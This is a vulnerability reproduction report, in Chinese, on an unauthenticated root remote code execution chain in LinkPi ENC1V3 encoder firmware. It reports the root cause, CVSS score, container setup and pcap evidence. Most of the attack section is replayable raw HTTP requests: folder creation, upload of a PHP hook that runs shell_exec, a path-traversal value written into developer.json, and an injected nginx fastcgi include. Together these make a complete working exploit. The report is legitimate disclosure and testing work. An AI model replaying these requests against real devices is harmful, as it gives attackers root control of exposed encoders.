# VULN-relay-devmode-nginxconf-rce —— LinkPi ENC1V3 20260930 未认证启用开发者模式 + `mk_nginx_dev.sh` 路径穿越改写 nginx 配置 → root RCE（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1V3（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:f614d7a61e5ced506a16140f7f0b6e3fea299d997d47047b264a486a6543fc26`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Conf::updateDeveloperConf()`（`link/ctx/conf.php`）→ `/link/script/shell/mk_nginx_dev.sh` → `/usr/nginx/conf/web.conf`
- 根因：
  - `/link/webflex/link/relay.php` 未鉴权即派发 `Link\Ctx\<class>::<func>`；`Conf::updateDeveloperConf($param)` 把请求 JSON 写进 `/link/script/config/developer.json`，并在 `enable` 为真时 `exec('/link/script/shell/mk_nginx_dev.sh')`。
  - `mk_nginx_dev.sh` 把 `developer.json.current` 直接拼进路径（`/link/script/project/${active_project}/project.json`、`${web_dir}`、`${nginx_include_path}`），不做 `..` 或路径校验：`current="../../../root/usb/<dir>"` 可逃出 `/link/script/project` 指到攻击者自己的 `/root/usb/<dir>`。
  - `project.json` 的 `nginx.root`/`nginx.includeFile` 被拼成 `include <path>;` 写进生成的 server{} 块（`/usr/nginx/conf/script.conf` → 覆盖 `web.conf` → `nginx -s reload`），攻击者上传的 include 文件因此进入 nginx 配置（可设任意 `fastcgi_param SCRIPT_FILENAME`）。
  - php-fpm 以 root 运行（`-R`）；`GET /<hook>.php` 由注入的 fastcgi location 把 `/root/usb/<dir>/w/<hook>.php` 交给 php-fpm 执行 → root RCE。
- 触发：未认证四段链：`/link/relay.php root/createStorageFolder` 建目录 → `/link/upd/uploadStorage.php` 上传 `project.json` / `hook.php` / `x.conf` → 两次 `/link/relay.php conf/updateDeveloperConf`（先 `enable=false` 落盘 `developer.json`，再 `enable=true` 触发 `mk_nginx_dev.sh`）→ `GET /<hook>.php`。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` 302 登录；`GET /hook_d22bf636.php` 触发前 404。
  - 未认证 `relay root/createStorageFolder` 与 `/link/upd/uploadStorage.php` 在 `/root/usb/dm_db60e1c2/{w,n}` 落地 `project.json`、`hook_d22bf636.php`、`x.conf`（均 200 `success`）。
  - `conf/updateDeveloperConf` 两次调用均返回 200 `保存成功`；只写 `developer.json`（`enable=false`）时 `GET /hook_d22bf636.php` 仍 404（对照），`enable=true` 后 nginx reload。
  - 触发后 `GET /hook_d22bf636.php` 返回 `DEVMODE_RV-a44648a94559c9683d90e9bd|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`；vendor `/login.php` 不再是 200（404，`web.conf` 已被 `script.conf` 覆盖）。
- 证据：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `7cf446654a716311d7fca0d1ed7d5fda1116a3c18d87bdc36220d9e8bfdc5c66`）、`poc/VULN-relay-devmode-nginxconf-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：出厂默认（`/link/webflex/link/relay.php` 无会话检查；php-fpm 以 root 运行；`/link/script/{config,project,shell}` 出厂即存在——ENC1V3 rootfs 的 `/link/script` 含 `config developer example project shell update`）。触发条件：能访问 Web 端口 80；全链路无需任何凭据/会话。
- 容器复现的前置（见 §3「本轮改动」）：`mk_nginx_dev.sh` 用 `procExists nginx`（`ps -eo comm | grep -w nginx`）决定 reload 还是另起 nginx；容器入口用 `qemu-arm-static` 启动 vendor nginx，comm 为 `qemu-arm-static`。真机上 nginx 原生运行（comm=nginx），因此本轮用 `docker exec` 把同一个 vendor nginx 二进制改为直接执行（本机内核 binfmt_misc 执行 ARM32，`ps` 显示 comm=`nginx`），不改镜像与厂商文件，之后走真机路径。
- 与已交付条目的关系：`VULN-relay-ctx-cmdinj-multi` 是同一未认证 relay 派发器下各方法的 `exec` 命令注入；本条不是命令注入（参数不经 shell），而是 `updateDeveloperConf` 把请求数据写进 `developer.json`、`mk_nginx_dev.sh` 以 `current` 作路径组件（路径穿越）读取攻击者上传的 `project.json`，把攻击者 include 文件写进 nginx server 配置 → 注入 fastcgi location → 执行上传的 PHP。与 `VULN-relay-updaterecordfilesname-traversal-rce`（目录 rename 到 webroot）也不同。
- 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身只写 `/root/usb`（拒绝 `..`），不单独构成越界；它们是本链的落盘原语。
- 附加影响：`web.conf` 被 `script.conf` 覆盖后 vendor Web UI（/link/webflex）不再提供，直至还原（再调 `updateDeveloperConf` `enable=false` 或重启）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1v3-20260930.zip`（234,659,129 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-enc1v3-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`6e3064bc6703906a7b05ccb0c015be317ac00727619eec62a0bb0eef431e41ef`
  - `rootfs.ext4`（Android sparse ext4，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`38f0d85beb94cf2cc6aa587765c17c1dd467260d615c5212ccd71fd65ed069d9`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`baa446aa4101b861e0fd29956d6626807d916cd3382538c5814c789cea93747d`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 20260930 的 UBIFS rootfs **逐字节一致**
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`；
    `/link/shell` 仅 `init/chip.sh` 不同（SS524V100 硬件初始化）。
  - ENC1V3 独有：`/link/script/`（`config developer example project shell update`，含 `shell/mk_nginx_dev.sh` 与示例工程 `project/EncoderJS`），
    `/link/bin/Scriptor`、`/link/bin/IT6630`；`hardware.json` 的 `gpio.type` 默认为 `sysfs`。
- **镜像**：`linkpi-enc1v3:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:f614d7a61e5ced506a16140f7f0b6e3fea299d997d47047b264a486a6543fc26`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值，ENC1V3 的 php-fpm 8.0.28 为动态链接，缺该变量会找不到 `libonig.so.5`）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；容器入口用 qemu-arm-static 启动 vendor nginx（comm=qemu-arm-static），vendor `mk_nginx_dev.sh` 的 `procExists nginx`（`ps -eo comm | grep -w nginx`）因而不成立、会尝试另起一个 nginx 而不是 reload。因此本轮用 `docker exec` 结束该 qemu 进程并以同一 vendor nginx 二进制直接执行（本机内核 binfmt_misc 执行 ARM32，`ps -eo comm` 显示 `nginx`，实际解释器为 `/usr/bin/qemu-arm`；二进制与镜像均未改），之后走真机路径。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1v3_20260930 linkpi-enc1v3:20260930
PORT=$(docker port linkpi_enc1v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec linkpi_enc1v3_20260930 /hostbin/busybox sh -c 'kill $(cat /usr/nginx/logs/nginx.pid) 2>/dev/null; sleep 0.5; rm -f /usr/nginx/logs/nginx.pid'
docker exec -d linkpi_enc1v3_20260930 /hostbin/busybox sh -c '/usr/nginx/sbin/nginx -p /usr/nginx'
# 等 /login.php 返回 200（此时 ps -eo comm 可见 comm=nginx）后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-devmode-nginxconf-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-devmode-nginxconf-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 | 0 |
| 17 | `GET /hook_d22bf636.php` | 404 | 16 |
| 30 | `POST /link/relay.php` | 200 | 70 |
| 44 | `POST /link/relay.php` | 200 | 70 |
| 58 | `POST /link/relay.php` | 200 | 70 |
| 72 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 86 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 100 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 114 | `POST /link/relay.php` | 200 | 70 |
| 127 | `GET /hook_d22bf636.php` | 404 | 16 |
| 140 | `POST /link/relay.php` | 200 | 70 |
| 153 | `GET /hook_d22bf636.php` | 200 | 95 |
| 165 | `GET /login.php` | 404 | 16 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=af3b2909afd387945bf7915a120b06c4; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /hook_d22bf636.php` → 404

```http
GET /hook_d22bf636.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：未认证 `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/dm_db60e1c2`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "dm_db60e1c2"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=99f212200eb2424c8cd40bb9159ea42a; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：准备：同上建子目录 `w`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_db60e1c2", "name": "w"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=ed442793f245dc7a305c20c3cdcd7c43; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 5 步：准备：建子目录 `n`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_db60e1c2", "name": "n"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=26fce729a509bf00b3759296b3c6eae9; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 6 步：准备：未认证 `POST /link/upd/uploadStorage.php` 上传 `project.json`（multipart 原文；`web.root=w`、`nginx.root=n`、`nginx.includeFile=x.conf`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 420
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe2fdbf2da51850bd1
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close

------vulprobe2fdbf2da51850bd1
Content-Disposition: form-data; name="path"

dm_db60e1c2
------vulprobe2fdbf2da51850bd1
Content-Disposition: form-data; name="file"; filename="project.json"
Content-Type: application/octet-stream

{"projectName": "dmprobe", "config": {"root": "c"}, "web": {"root": "w", "entryPage": "index.php"}, "nginx": {"root": "n", "includeFile": "x.conf"}}
------vulprobe2fdbf2da51850bd1--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=664406bbf91e7de7e2321e01b44b573e; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 7 步：准备：上传 `hook_d22bf636.php`（回显 nonce 与 `id`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 384
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobed7a67be544c865f7
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close

------vulprobed7a67be544c865f7
Content-Disposition: form-data; name="path"

dm_db60e1c2/w
------vulprobed7a67be544c865f7
Content-Disposition: form-data; name="file"; filename="hook_d22bf636.php"
Content-Type: application/octet-stream

<?php echo "DEVMODE_RV-a44648a94559c9683d90e9bd|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>
------vulprobed7a67be544c865f7--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=6fad6a0ea517815b005aa38cee1303bf; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 8 步：准备：上传 `x.conf`（nginx include：`location = /hook_d22bf636.php` + `fastcgi_param SCRIPT_FILENAME /root/usb/dm_db60e1c2/w/hook_d22bf636.php`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 789
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe42a7f95fa4466621
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close

------vulprobe42a7f95fa4466621
Content-Disposition: form-data; name="path"

dm_db60e1c2/n
------vulprobe42a7f95fa4466621
Content-Disposition: form-data; name="file"; filename="x.conf"
Content-Type: application/octet-stream

location = /hook_d22bf636.php {
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_param SCRIPT_FILENAME /root/usb/dm_db60e1c2/w/hook_d22bf636.php;
    fastcgi_param REQUEST_METHOD $request_method;
    fastcgi_param QUERY_STRING $query_string;
    fastcgi_param CONTENT_TYPE $content_type;
    fastcgi_param CONTENT_LENGTH $content_length;
    fastcgi_param REQUEST_URI $request_uri;
    fastcgi_param SERVER_PROTOCOL $server_protocol;
    fastcgi_param GATEWAY_INTERFACE CGI/1.1;
    fastcgi_param REMOTE_ADDR $remote_addr;
}

------vulprobe42a7f95fa4466621--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=52e8bb58e18dec4dc2c62f85dd687d9a; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 9 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=false`：把 `current=../../../root/usb/dm_db60e1c2` 写进 `/link/script/config/developer.json`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 106
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_db60e1c2", "enable": false}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=cf13b7b1845c856afa4ad34813a768d4; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 10 步：对照：只写 `developer.json` 后 `GET /hook_d22bf636.php` 仍 404

```http
GET /hook_d22bf636.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 11 步：触发 2：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=true`：`mk_nginx_dev.sh` 以 `current` 为路径组件读 `/root/usb/dm_db60e1c2/project.json`，把 `include .../n/x.conf` 写进 `web.conf` 并 reload nginx

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 105
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_db60e1c2", "enable": true}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=85095bfba7541691cc2238879faa1575; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 12 步：读回：`GET /hook_d22bf636.php` → 200，`DEVMODE_<nonce>|REMOTE=…|uid=0(root)…`（注入的 fastcgi location 执行上传的 PHP）

```http
GET /hook_d22bf636.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

DEVMODE_RV-a44648a94559c9683d90e9bd|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

### 第 13 步：对照：触发后 `GET /login.php` 不再是 200（vendor `web.conf` 已被 `script.conf` 覆盖）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a44648a94559c9683d90e9bd
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-devmode-nginxconf-rce.pcap`：**172 帧**；sha256 `7cf446654a716311d7fca0d1ed7d5fda1116a3c18d87bdc36220d9e8bfdc5c66`
- nonce：`RV-a44648a94559c9683d90e9bd`（MANIFEST 同名；PCAP 原始字节出现 **15** 次 = 13 个请求的 `X-Repro-Nonce` 头 + 上传的 hook PHP body 1 次 + `GET /hook_d22bf636.php` 响应 body 回显 1 次）
- 抓包：iface `lo0`，filter `tcp port 58011`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /hook_d22bf636.php -> 404 before trigger: HTTP 404` |
| PASS | `setup: relay root/createStorageFolder created /root/usb/dm_db60e1c2/{w,n} unauthenticated: HTTP 200 /dm_db60e1c2:success,dm_db60e1c2/w:success,dm_db60e1c2/n:success` |
| PASS | `setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf: HTTP 200 dm_db60e1c2/project.json:success,dm_db60e1c2/w/hook_d22bf636.php:success,dm_db60e1c2/n/x.conf:success` |
| PASS | `trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false): HTTP 200 status='success' msg='保存成功'` |
| PASS | `control: GET /hook_d22bf636.php still 404 after developer.json write (enable=false): HTTP 404` |
| PASS | `trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh: HTTP 200 status='success' msg='保存成功'` |
| PASS | `readback: GET /hook_d22bf636.php -> 200, uploaded PHP executed as root via injected nginx fastcgi location: HTTP 200 body[:120]='DEVMODE_RV-a44648a94559c9683d90e9bd/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced): HTTP 404` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（`/dashboard.php` 302 会话门；触发前 `/<hook>.php` 404；只写 `developer.json` 时 `/<hook>.php` 仍 404）+ 触发 + 可从他处复核的落盘/回显证据（`/root/usb/<dir>/w/<hook>.php` 经注入 fastcgi location 由 root php-fpm 执行，输出 nonce 与 `uid=0(root)`）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后 `web.conf` 是否被 `mk_nginx_dev.sh` 重新生成/保留未测。
- `project.json` 其它字段（`web.port` 改监听端口、`config.root` 指向别处）的进一步影响未逐项评估。
- `developer.json.current` 指向非 /root/usb 目录（不依赖上传）的利用变体未测。
- **扩展检索**：本轮是多条目补录轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同源交付（ARM32，SS524 同芯片族）：`/Users/xuan/SEC/chat/linkpi_uvc2_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`、`poc/VULN-relay-devmode-nginxconf-rce.py`
- 同源交付（aarch64）：`/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 固件内文件：`/link/webflex/link/relay.php`、`/link/webflex/link/ctx/conf.php`、`/link/script/shell/mk_nginx_dev.sh`、`/link/webflex/link/upd/uploadStorage.php`、`/link/webflex/link/ctx/root.php`（`createStorageFolder`）
